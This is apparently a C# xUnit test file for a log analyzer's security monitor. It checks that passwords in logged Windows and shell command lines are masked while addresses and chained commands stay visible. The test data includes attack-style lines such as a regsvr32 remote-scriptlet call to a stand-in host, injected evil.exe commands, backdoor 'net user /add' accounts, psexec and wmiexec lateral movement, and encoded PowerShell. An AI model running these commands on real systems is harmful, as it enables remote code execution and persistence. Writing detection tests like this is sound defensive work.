using System;
using System.Diagnostics;
using System.Linq;
using System.Text;
using LogAnalyzer.Core.Services;
using LogAnalyzer.Core.Services.Network;
using LogAnalyzer.Testing;
using Xunit;
using static LogAnalyzer.UI.Tests.WindowsEvents;

namespace LogAnalyzer.UI.Tests
{
    /// <summary>Wave 10: a password is never shown; the address of the attacker, paths and switches stay readable.</summary>
    public class Wave10SecretTests
    {
        private const string M = "•••";

        [Theory]
        // passwords
        [InlineData(@"net use \\srv\c$ /user:PC\adm Parola", @"net use \\srv\c$ /user:PC\adm " + M)]
        [InlineData("net user /add ana Parola", "net user /add ana " + M)]
        [InlineData(@"cmd /c ""net user ana Parola /add""", @"cmd /c ""net user ana " + M + @" /add""")]
        [InlineData("tool --password=Parola x", "tool --password=" + M + " x")]
        [InlineData("wget --ftp-password Parola ftp://192.0.2.7/a", "wget --ftp-password " + M + " ftp://192.0.2.7/a")]
        [InlineData(@"sc create s binPath= C:\a.exe obj= .\adm password= Parola", @"sc create s binPath= C:\a.exe obj= .\adm password= " + M)]
        [InlineData("Server=db;User Id=sa;Password = Pa ro la;", "Server=db;User Id=sa;Password = " + M + ";")]
        [InlineData("mysql -u root -pParola -h 192.0.2.7", "mysql -u root -p" + M + " -h 192.0.2.7")]
        [InlineData("plink -ssh root@192.0.2.7 -pw Parola", "plink -ssh root@192.0.2.7 -pw " + M)]
        [InlineData("sshpass -pParola ssh -p 2222 root@192.0.2.7", "sshpass -p" + M + " ssh -p 2222 root@192.0.2.7")]
        [InlineData("sshpass -p Parola ssh root@192.0.2.7", "sshpass -p " + M + " ssh root@192.0.2.7")]
        [InlineData(@"psexec \\192.0.2.7 -u LAB\adm -p Parola cmd", @"psexec \\192.0.2.7 -u LAB\adm -p " + M + " cmd")]
        [InlineData("curl -u ana:Parola http://192.0.2.7/a", "curl -u ana:" + M + " http://192.0.2.7/a")]
        [InlineData("ConvertTo-SecureString Parola -AsPlainText -Force", "ConvertTo-SecureString " + M + " -AsPlainText -Force")]
        [InlineData("$p='Parola'; $s = ConvertTo-SecureString $p -AsPlainText -Force", "$p=" + M + "; $s = ConvertTo-SecureString $p -AsPlainText -Force")]
        [InlineData("$c.Password = \"Parola\"", "$c.Password = " + M)]
        [InlineData(@"cmd /c """"C:\a b\x.exe"" -p Parola""", @"cmd /c """"C:\a b\x.exe"" -p " + M + @"""")]
        [InlineData(@"powershell -Command ""net use \\srv\d Parola""", @"powershell -Command ""net use \\srv\d " + M + @"""")]
        // what stays readable
        [InlineData("regsvr32 /s /n -u -i:http://203.0.113.9/a.sct scrobj.dll", "regsvr32 /s /n -u -i:http://203.0.113.9/a.sct scrobj.dll")]
        [InlineData(@"forfiles /p C:\Windows\System32 /m a.exe /c calc.exe", @"forfiles /p C:\Windows\System32 /m a.exe /c calc.exe")]
        [InlineData("forfiles /p logs /m *.log", "forfiles /p logs /m *.log")]
        [InlineData(@"xcopy /p C:\a \\192.0.2.7\b", @"xcopy /p C:\a \\192.0.2.7\b")]
        [InlineData("tool -p http://203.0.113.9/x", "tool -p http://203.0.113.9/x")]
        [InlineData("ssh -p 2222 root@192.0.2.7", "ssh -p 2222 root@192.0.2.7")]
        [InlineData(@"msbuild a.proj /p:Configuration=Release", @"msbuild a.proj /p:Configuration=Release")]
        [InlineData("Get-ChildItem x | Select-Object -PassThru", "Get-ChildItem x | Select-Object -PassThru")]
        [InlineData(@"$path = 'C:\a'; $c = Get-Credential", @"$path = 'C:\a'; $c = Get-Credential")]
        [InlineData(@"net use Z: /delete /y", @"net use Z: /delete /y")]
        public void The_password_is_hidden_and_nothing_else(string input, string expected) => Hides(input, expected);

        /// <summary>Also a second time: a text passes the mask again in the outputs, and must not change any more.</summary>
        private static void Hides(string input, string expected)
        {
            Assert.Equal(expected, EventFacts.Shown(input, 2000));
            Assert.Equal(expected, EventFacts.Shown(expected, 2000));
        }

        // review R11B, H1: a program glued to an operator or a bracket
        [Theory]
        [InlineData("cmd /c whoami&net user ana Parola1 /add", "cmd /c whoami&net user ana " + M + " /add")]
        [InlineData("cmd /c whoami&&net user ana Parola1 /add", "cmd /c whoami&&net user ana " + M + " /add")]
        [InlineData("echo a|net user ana Parola1 /add", "echo a|net user ana " + M + " /add")]
        [InlineData("hostname||net user ana Parola1", "hostname||net user ana " + M)]
        [InlineData("hostname;net user ana Parola1 /add", "hostname;net user ana " + M + " /add")]
        [InlineData("Invoke-Command -ScriptBlock {net user ana Parola1 /add}", "Invoke-Command -ScriptBlock {net user ana " + M + " /add}")]
        [InlineData("Invoke-Command -ScriptBlock {net user ana Parola1}", "Invoke-Command -ScriptBlock {net user ana " + M + "}")]
        [InlineData("iex('net user ana Parola1 /add')", "iex('net user ana " + M + " /add')")]
        [InlineData("$(net user ana Parola1 /add)", "$(net user ana " + M + " /add)")]
        [InlineData("$(net user ana Parola1)", "$(net user ana " + M + ")")]
        [InlineData("@net user ana Parola1 /add", "@net user ana " + M + " /add")]
        [InlineData("cd x&7z a a.7z -pParola1", "cd x&7z a a.7z -p" + M)]
        [InlineData("cd x&&curl -uuser:Parola1 http://192.0.2.7", "cd x&&curl -uuser:" + M + " http://192.0.2.7")]
        [InlineData(@"whoami&net use \\srv\d Parola1", @"whoami&net use \\srv\d " + M)]
        // an @ inside a word is a letter of the password
        [InlineData("net user ana P@ssw0rd /add", "net user ana " + M + " /add")]
        // PowerShell passes 'Par&ola1' on without its quotation marks: the second half is not shown either
        [InlineData("net user ana Par&ola1 /add", "net user ana " + M + "&" + M + " /add")]
        [InlineData("net user ana Par^&ola1 /add", "net user ana " + M + "^&" + M + " /add")]
        [InlineData("net user ana Par(ola)1 /add", "net user ana " + M + "(" + M + ")" + M + " /add")]
        [InlineData("net user ana \"Par&ola 1\" /add", "net user ana " + M + " /add")]
        [InlineData("net user ana \"Par ola1", "net user ana " + M)]
        public void An_operator_glued_to_a_command_hides_nothing_from_the_mask(string input, string expected) => Hides(input, expected);

        // review R11B, L3 and L4: the mask covers the password, not the command after it and not an address
        [Theory]
        [InlineData(@"net user admin x&C:\Users\Public\evil.exe&whoami", "net user admin " + M + @"&C:\Users\Public\evil.exe&whoami")]
        [InlineData(@"net user admin x;C:\Users\Public\evil.exe", "net user admin " + M + @";C:\Users\Public\evil.exe")]
        [InlineData("net user admin x|whoami", "net user admin " + M + "|whoami")]
        [InlineData("net user admin x & evil.exe", "net user admin " + M + " & evil.exe")]
        [InlineData("net user admin \"x\\\" & evil.exe", "net user admin " + M + " & evil.exe")]
        [InlineData("net user admin \"x & evil.exe", "net user admin " + M + " & evil.exe")]
        [InlineData("net user admin ^\"x & evil.exe", "net user admin " + M + " & evil.exe")]
        [InlineData("psexec \\\\srv -u a -p \"x\\\"y\" C:\\evil.exe", "psexec \\\\srv -u a -p " + M + " C:\\evil.exe")]
        [InlineData("start http://a:b&C:\\evil.exe&rem@x", "start http://a:" + M + "&C:\\evil.exe&rem@x")]
        [InlineData("net user ana Parola1>nul", "net user ana " + M + ">nul")]
        [InlineData("net >nul user ana Parola1 2>&1", "net >nul user ana " + M + " 2>&1")]
        [InlineData("tool --password=http://203.0.113.9/evil.ps1", "tool --password=http://203.0.113.9/evil.ps1")]
        [InlineData(@"tool --password C:\Users\Public\evil.exe", @"tool --password C:\Users\Public\evil.exe")]
        public void A_second_command_or_an_address_does_not_disappear_behind_the_mask(string input, string expected) => Hides(input, expected);

        // review R11B, M2
        [Theory]
        [InlineData("sqlcmd -S srv -U sa -PParola1 -Q x", "sqlcmd -S srv -U sa -P" + M + " -Q x")]
        [InlineData("osql -U sa -P Parola1", "osql -U sa -P " + M)]
        [InlineData("bcp db.dbo.t out f.txt -U sa -PParola1 -c", "bcp db.dbo.t out f.txt -U sa -P" + M + " -c")]
        [InlineData(@"psexec \\srv -u adm -pParola1 cmd", @"psexec \\srv -u adm -p" + M + " cmd")]
        [InlineData(@"psexec \\srv -u adm -p 1234 cmd", @"psexec \\srv -u adm -p " + M + " cmd")]
        [InlineData("powershell -Command \"ConvertTo-SecureString \\\"Parola1\\\" -AsPlainText -Force\"", "powershell -Command \"ConvertTo-SecureString " + M + " -AsPlainText -Force\"")]
        [InlineData("powershell -Command \"$password = \\\"Parola1\\\"; x\"", "powershell -Command \"$password = " + M + "; x\"")]
        [InlineData("powershell \"ConvertTo-SecureString \"\"Parola1\"\" -AsPlainText\"", "powershell \"ConvertTo-SecureString " + M + " -AsPlainText\"")]
        [InlineData("New-Object Net.NetworkCredential('adm','Parola1')", "New-Object Net.NetworkCredential('adm'," + M + ")")]
        [InlineData("[System.Net.NetworkCredential]::new(\"adm\", \"Parola1\", \"dom\")", "[System.Net.NetworkCredential]::new(\"adm\", " + M + ", \"dom\")")]
        [InlineData("set PGPASSWORD=Parola1&&psql -h srv", "set PGPASSWORD=" + M + "&&psql -h srv")]
        [InlineData("set PGPASSWORD=Par ola1& psql -h srv", "set PGPASSWORD=" + M + "& psql -h srv")]
        [InlineData("$env:PGPASSWORD='Parola1'; psql", "$env:PGPASSWORD=" + M + "; psql")]
        [InlineData("setx PGPASSWORD Parola1 /m", "setx PGPASSWORD " + M + " /m")]
        [InlineData(@"reg add HKLM\SOFTWARE\x\Winlogon /v DefaultPassword /t REG_SZ /d Parola1 /f", @"reg add HKLM\SOFTWARE\x\Winlogon /v DefaultPassword /t REG_SZ /d " + M + " /f")]
        [InlineData(@"reg add HKLM\SOFTWARE\x\Winlogon /d Parola1 /v DefaultPassword /f", @"reg add HKLM\SOFTWARE\x\Winlogon /d " + M + " /v DefaultPassword /f")]
        [InlineData(@"Set-ItemProperty -Path HKLM:\x -Name DefaultPassword -Value 'Parola1'", @"Set-ItemProperty -Path HKLM:\x -Name DefaultPassword -Value " + M)]
        [InlineData("curl -H \"Authorization: Basic YWRtOlBhcm9sYTE=\" http://192.0.2.7", "curl -H \"Authorization: Basic " + M + "\" http://192.0.2.7")]
        [InlineData("rar a -hpParola1 a.rar x", "rar a -hp" + M + " a.rar x")]
        [InlineData("7z a \"-pPar ola1\" a.7z x", "7z a \"-p" + M + "\" a.7z x")]
        [InlineData("curl -su ana:Parola1 http://192.0.2.7", "curl -su ana:" + M + " http://192.0.2.7")]
        [InlineData("curl -d '{\"user\":\"ana\",\"password\":\"Parola1\"}' http://192.0.2.7", "curl -d '{\"user\":\"ana\",\"password\":\"" + M + "\"}' http://192.0.2.7")]
        [InlineData("curl -d \"{\\\"password\\\":\\\"Parola1\\\"}\" http://192.0.2.7", "curl -d \"{\\\"password\\\":\\\"" + M + "\\\"}\" http://192.0.2.7")]
        [InlineData("wmiexec.py dom/adm:P@rola1@192.0.2.5 whoami", "wmiexec.py dom/adm:" + M + "@192.0.2.5 whoami")]
        [InlineData("net users ana Parola1 /add", "net users ana " + M + " /add")]
        [InlineData("cmd /c n^et user ana Parola1", "cmd /c n^et user ana " + M)]
        [InlineData("cmd /c \"powershell -Command \\\"net user ana Parola1\\\"\"", "cmd /c \"powershell -Command \\\"net user ana " + M + "\\\"\"")]
        [InlineData("schtasks /create /tn x /tr \"C:\\a b\\x.exe -p Parola1\" /ru ana /rp Parola2", "schtasks /create /tn x /tr \"C:\\a b\\x.exe -p " + M + "\" /ru ana /rp " + M)]
        [InlineData("docker login -u ana -p Parola1 reg.lab", "docker login -u ana -p " + M + " reg.lab")]
        // a command quoted inside a sentence of a finding
        [InlineData("a rulat „cmd /c \"net user ana Parola1\"” (ana, 12:33)", "a rulat „cmd /c \"net user ana " + M + "\"” (ana, 12:33)")]
        public void The_other_ways_to_write_a_password_in_a_command_are_hidden(string input, string expected) => Hides(input, expected);

        /// <summary>„-p” is a port, a folder, a property or a setting in most programs; and our own sentences name these commands.</summary>
        [Theory]
        [InlineData("tool -p 443")]
        [InlineData("nmap -p 80,443 192.0.2.0/24")]
        [InlineData("nc -l -p 4444")]
        [InlineData("docker run -p 127.0.0.1:8080:80 -u 1000:1000 nginx")]
        [InlineData("python -m http.server -p 8000")]
        [InlineData("psql -h srv -p 5432 -U ana")]
        [InlineData("mkdir -p dir")]
        [InlineData("cmd /c mkdir -p dir/a")]
        [InlineData("foo /p:Configuration=Release")]
        [InlineData("Get-ChildItem -Path logs -Recurse")]
        [InlineData("route -p add 10.1.0.0 mask 255.255.0.0 10.0.0.1")]
        [InlineData("del /p fisier.txt")]
        [InlineData("netstat -p tcp")]
        [InlineData("sqlcmd -E -p 1")]
        [InlineData("mysql -u root -p baza")]
        [InlineData("powershell -ExecutionPolicy Bypass -File a.ps1")]
        [InlineData("net user ana")]
        [InlineData("net user ana *")]
        [InlineData("net user ana /passwordreq:yes")]
        [InlineData("net localgroup administrators ana /add")]
        [InlineData("net use \\\\srv\\ipc$ \"\" /user:\"\"")]          // an empty password is a fact of its own
        [InlineData(@"reg query HKLM\x /v DefaultPassword")]
        [InlineData(@"reg add HKLM\x /v fPromptForPassword /t REG_DWORD /d 1 /f")]
        [InlineData("ClearTextPassword = 0")]
        [InlineData("DefaultPassword = (prezentă, nu se afișează)")]
        [InlineData("$password = Get-Content x.txt")]
        [InlineData("git clone git@example.com:a/b.git")]
        [InlineData("docker pull a/b:1.2@sha256:0123456789abcdef")]
        [InlineData("cont:ana@firma.local")]
        [InlineData("http://192.0.2.7:8080/a?m=user@example.com")]
        [InlineData("Rulați „net user Guest” (sau numele tradus al contului) și verificați linia „Account active”.")]
        [InlineData("PowerShell: net user \"ana\" → linia „Account active”")]
        [InlineData("comanda de creare a unui cont nou („net user … /add”); rezultatul nu se vede")]
        [InlineData("„net user <numele contului> /active:no”.")]
        public void What_only_looks_like_a_password_stays_readable(string text) => Hides(text, text);

        private static string Encoded(string script) => Convert.ToBase64String(Encoding.Unicode.GetBytes(script));

        [Fact]
        public void An_encoded_command_that_holds_a_password_is_hidden_and_one_without_stays()
        {
            var secret = "powershell -enc " + Encoded("net user ana Parola /add");
            Assert.Equal("powershell -enc " + M, EventFacts.Shown(secret));
            var plain = "powershell -enc " + Encoded("Get-Process | Out-Null");
            Assert.Equal(plain, EventFacts.Shown(plain));
            // also inside quotation marks
            foreach (var (before, after) in new[] { ("cmd /c \"", "\""), ("schtasks /create /tn x /tr \"", "\" /sc once") })
            {
                Assert.Equal(before + "powershell -enc " + M + after, EventFacts.Shown(before + secret + after, 2000));
                Assert.Equal(before + plain + after, EventFacts.Shown(before + plain + after, 2000));
            }
            var judged = EventRules.Judge(Started(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", secret))!;
            var all = judged.Explanation + judged.Plain + judged.Item;
            Assert.DoesNotContain("Parola", all);
            Assert.DoesNotContain(Encoded("net user ana Parola /add"), all);
            Assert.Contains("net user ana " + M, all);
        }

        [Theory]
        [InlineData(@"C:\Windows\System32\regsvr32.exe", "regsvr32 /s /n -u -i:http://203.0.113.{0}/a.sct scrobj.dll")]
        [InlineData(@"C:\Windows\System32\net.exe", "net user ana Parola{0} /add")]
        public void A_second_attack_with_another_address_or_password_is_another_alert(string program, string line)
        {
            var (rules, throttle) = (new LiveSecurityMonitoringEngine(), new LiveAlertThrottle());
            var admitted = new[] { 1, 2, 2 }.Count(i => { var e = Started(program, string.Format(line, i)); return throttle.Admit(rules.EvaluateLiveEvent(e)!, e); });
            Assert.Equal(2, admitted);
        }

        [Theory]
        [InlineData("net use ")]
        [InlineData("-p ")]
        [InlineData("$passwordpassword")]
        [InlineData("password= ")]
        [InlineData("://a:")]
        [InlineData("\"")]
        [InlineData("' ")]
        [InlineData("ConvertTo-SecureString ")]
        [InlineData("set password=")]
        [InlineData("\"\"a ")]
        [InlineData("-p \"x\\\" ")]
        [InlineData("net user a \"b&")]
        [InlineData("net user a b&c")]
        [InlineData("{net user a b")]
        [InlineData("(")]
        [InlineData("^")]
        [InlineData("a/b:c@d ")]
        [InlineData("\"password\":\"")]
        [InlineData("NetworkCredential('a',")]
        [InlineData("PSCredential ")]
        [InlineData("-enc AAAA ")]
        public void A_hundred_thousand_characters_are_masked_in_linear_time(string piece)
        {
            var text = "cmd /c " + string.Concat(Enumerable.Repeat(piece, 100_000 / piece.Length + 1));
            var clock = WorkClock.StartNew();
            EventFacts.Shown(text);
            EventFacts.ShownFrom(text, 50_000, 240);
            Assert.True(clock.Elapsed < TimeSpan.FromSeconds(3), $"{clock.Elapsed}");
        }
    }
}
